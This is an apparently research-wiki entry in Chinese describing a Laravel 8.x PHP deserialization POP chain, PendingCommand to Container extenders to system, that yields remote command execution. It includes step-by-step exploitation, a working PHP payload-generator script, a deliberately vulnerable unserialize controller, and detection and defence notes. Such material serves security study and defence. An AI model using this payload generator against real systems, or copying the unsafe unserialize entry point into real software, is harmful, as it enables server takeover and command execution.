---
id: web-php-deserialization-laravel8-pendingcommand-container-extenders-system-rce
title: Laravel 8.x POP 链：PendingCommand::__destruct 经 Container::make/resolve 的 extenders 回调 system 命令执行
type: scenario
domain: web
path: web/php/deserialization
technique: laravel8-pendingcommand-container-resolve-extenders-system-rce
aliases:
- Laravel 8.x 反序列化 RCE
- Illuminate\Testing\PendingCommand POP 链
- Container resolve extenders system
- Laravel PendingCommand unserialize gadget
- aliases bindings instances extenders 属性污染
tags:
- php
- laravel
- deserialization
- pop-chain
- destruct
- container
- extenders
- system
- rce
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: Laravel 8.x
verification:
  verified_by: verifier-V859
  verified_at: '2026-11-16T12:38:49+08:00'
  notes: 已对照原文10088全文与23图核对：链 PendingCommand::__destruct→run→app->make(Kernel)->Container::make→resolve；aliases[Contracts\Console\Kernel]=4ny0ne、bindings concrete=4ut15m、instances 命令串、extenders[4ny0ne]=system 均与原文/截图一致；原文小结中 extenders 键 4nyone 系笔误，截图证实为 4ny0ne；需 test.expectedOutput 对象、命令先执行后抛 Call to a member function call() on string 亦与原文一致。未验证点：PHP8 兼容性（原文仅 PHP7.3.4）、--no-dev 时 mockery 缺失中断链为防御性推断
---

## 一句话结论

Laravel 8.x（laravel/framework）自带完整 POP 链：`Illuminate\Testing\PendingCommand::__destruct()` 在 `hasExecuted` 为假时调用 `run()`，用攻击者可控的 `app`（`Illuminate\Container\Container` 实例）执行 `make(Kernel::class)`；`Container::resolve()` 先经可控 `aliases` 把抽象名重定向，再经可控 `bindings`/`instances` 使「被解析对象」变成命令字符串，最后遍历可控 `extenders` 把 `system` 作为回调调用，实现任意命令执行。只要业务存在攻击者可控的 `unserialize()` 入口即可利用。

## 原理

- **入口**：`PendingCommand::__destruct()` 判断 `if ($this->hasExecuted) return; $this->run();`。`hasExecuted` 是可序列化写入的 protected 属性，置 `false` 即进入 `run()`。
- **进入 Container**：`run()` 先执行 `$mock = $this->mockConsoleOutput();`，再执行 `$exitCode = $this->app->make(Kernel::class)->call(...)`。`$this->app` 可控，替换为 `Illuminate\Container\Container` 对象后，`make()` 即进入 `return $this->resolve($abstract, $parameters)`。
- **别名重定向**：首次 `make(Kernel::class)` 的 `$abstract` 看似固定，但 `resolve()` 开头先执行 `$abstract = $this->getAlias($abstract)`；`getAlias()` 会递归查 `$this->aliases[$abstract]`。序列化时设置 `aliases["Illuminate\Contracts\Console\Kernel"] = "4ny0ne"`，`$abstract` 就被换成攻击者可控的字符串。
- **concrete 可控**：`resolve()` 中 `$concrete = $this->getConcrete($abstract)`（无 contextual 绑定时 `getContextualConcrete` 返回 null），`getConcrete()` 查 `$this->bindings[$abstract]['concrete']`；设置 `bindings["4ny0ne"] = ["concrete" => "4ut15m"]` 后 `$concrete = "4ut15m"`。
- **第二次 make 返回命令串**：`isBuildable($concrete, $abstract)` 仅在 `$concrete === $abstract` 或 concrete 为 `Closure` 时为真；本例两者不等且非闭包，返回 false，于是走 `$object = $this->make($concrete)`，即第二次 `resolve("4ut15m")`。第二次解析中 `isset($this->instances["4ut15m"]) && !$needsContextualBuild` 命中 `instances` 缓存分支，直接 `return $this->instances["4ut15m"]`——该值就是攻击者放入的命令字符串。
- **sink**：回到首次 `resolve()`，`foreach ($this->getExtenders($abstract) as $extender) { $object = $extender($object, $this); }`。`getExtenders()` 读取 `$this->extenders[$this->getAlias($abstract)]`；设置 `extenders["4ny0ne"] = "system"` 后，等价于执行 `system("命令字符串", $this)`，命令落地。`system()` 返回最后一行输出（字符串），随后 `->call()` 在字符串上调用会抛 “Call to a member function call() on string”，但命令已在抛错前执行，响应里可见命令输出。
- **为什么成立**：`Container` 的 `aliases`、`bindings`、`instances`、`extenders` 都是 protected 属性，反序列化时可由序列化串直接赋值；而 `resolve()` 的两个正常设计——别名可重定向、extender 是任意 callable 且以被构建对象为第一个参数——在属性全可控时叠加成「用任意函数处理任意参数」的调用原语。`PendingCommand` 只是把 `__destruct → make()` 这条触发路径接出来的壳。
- **细节**：`extenders` 的键必须与 `aliases` 目标值完全一致（`4ny0ne`），否则 `getExtenders()` 取不到回调。`PendingCommand::$test` 需为带 `expectedOutput` 数组属性的对象，否则 `mockConsoleOutput()` 在 `make()` 之前就抛 “Trying to get property 'expectedOutput' of non-object”。

## 触发条件

- 目标为 Laravel 8.x（含 `Illuminate\Testing\PendingCommand`），且业务存在对攻击者可控数据调用 `unserialize()` 的入口（演示入口为控制器里 `unserialize($_GET['id'])`）。
- 目标 `vendor` 中加载了 mockery（Laravel 默认安装含 require-dev 的 mockery/mockery；生产环境 `--no-dev` 安装时 `mockConsoleOutput()` 内的 `Mockery::mock` 会因类不存在而中断链路）。
- `PendingCommand`、`Container` 等类可被自动加载；`tests/Feature/ExampleTest`（或任何带 `expectedOutput` 属性的类）在目标侧存在/可自动加载（默认 Laravel 骨架自带）。
- PHP 版本与原文环境（PHP 7.3.4）兼容；PHP 8 对内部函数引用参数的类型检查更严，未在原文验证。

## 利用步骤

1. 确认目标使用 Laravel 8.x 且存在可控 `unserialize()` 入口。
2. 构造对象图：`PendingCommand`（`test`=带 `expectedOutput=[]` 的对象，`app`=`Container`，`parameters=[]`，`hasExecuted=false`）；`Container` 设置 `aliases[Kernel 接口全名]="4ny0ne"`、`bindings["4ny0ne"]=["concrete"=>"4ut15m"]`、`instances["4ut15m"]=命令`、`extenders["4ny0ne"]="system"`。
3. 用 PHP 生成序列化串（protected 属性序列化为 `\0*\0name`，手写易错，应尽量用 PHP `serialize()` 生成）。
4. 按入口要求提交（演示为 GET 参数直接传序列化串）。请求结束、对象析构时触发 `__destruct → run → make → resolve → system(命令)`。
5. 响应中可能出现命令输出与 “Call to a member function call() on string” 报错，二者同时出现即证明命令已执行。

## PoC

生成器脚本（类桩只用于本地生成与目标同名的对象图，属性可见性与真实类一致）：

```php
<?php
namespace Illuminate\Testing {
    class PendingCommand {
        protected $test;
        protected $app;
        protected $command;
        protected $parameters;
        protected $hasExecuted = false;
        public function __construct($test, $app) {
            $this->test = $test;
            $this->app = $app;
            $this->command = 'id';
            $this->parameters = [];
        }
    }
}
namespace Illuminate\Container {
    class Container {
        protected $bindings = [];
        protected $instances = [];
        protected $aliases = [];
        protected $extenders = [];
        public function __construct() {
            $this->aliases['Illuminate\Contracts\Console\Kernel'] = '4ny0ne';
            $this->bindings['4ny0ne'] = ['concrete' => '4ut15m'];
            $this->instances['4ut15m'] = 'echo fine!4ut15m';   // 要执行的命令
            $this->extenders['4ny0ne'] = 'system';
        }
    }
}
namespace Tests\Feature {
    class ExampleTest {
        protected $expectedOutput = [];
    }
}
namespace {
    $payload = new \Illuminate\Testing\PendingCommand(
        new \Tests\Feature\ExampleTest(),
        new \Illuminate\Container\Container()
    );
    echo serialize($payload), PHP_EOL;
}
```

目标端路由/控制器（仅示意入口）：

```php
public function index() {
    if (isset($_GET['id'])) {
        $id = @unserialize($_GET['id']);
    }
    return 'hello';
}
```

## 变体与关联

- `extenders["4ny0ne"]` 可换成 `exec`、`passthru`、`shell_exec` 等函数名；第一个参数即 `instances` 里的命令串。第二个参数传入 `$this`（Container 对象）作为引用参数，原文在 PHP 7.3.4 下实测可用；PHP 8 的 by-ref 类型检查更严格，未验证。
- `instances` 缓存分支是让第二次 `make()` 返回可控值的关键；若不用 `instances`，也可让 `bindings` 链多次重定向到其他可返回字符串的分支，但原文只用 `instances` 一条。
- 关联同框架其它 POP 链（不同入口/不同版本）：[[web-php-deserialization-laravel918-pendingbroadcast-queue-dispatcher-call-user-func-rce]]、[[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]、[[web-php-deserialization-laravel51-windowspipes-view-databasemanager-call-user-func]]。
- 该链不依赖具体 CVE 编号，属「框架自带类的属性污染 + 回调原语」组合；同类思路可审计其它持有 `extenders`/回调数组属性的容器实现。

## 检测与防御

- 禁止对用户输入调用 `unserialize()`，改用 JSON 等无对象反序列化的格式；必须反序列化时用 `allowed_classes` 白名单，封禁 `PendingCommand`、`Container` 等 gadget 类。
- 生产部署使用 `composer install --no-dev`，可去掉 mockery/phpunit 等测试依赖，提高该链的利用门槛，但不能替代 `unserialize` 修复。
- 审计：全量搜索 `unserialize(` 入口；关注 `Illuminate\Container\Container` 的 `extenders`/`bindings`/`aliases` 是否可能被外部写值。
- 检测：请求参数出现序列化结构（`O:`、`\0*\0`）或含 `Illuminate\Testing\PendingCommand`、`Illuminate\Container\Container`、`hasExecuted`、`extenders` 特征；日志出现 “Trying to get property 'expectedOutput' of non-object” 或 “Call to a member function call() on string”；Web 进程出现异常命令行。
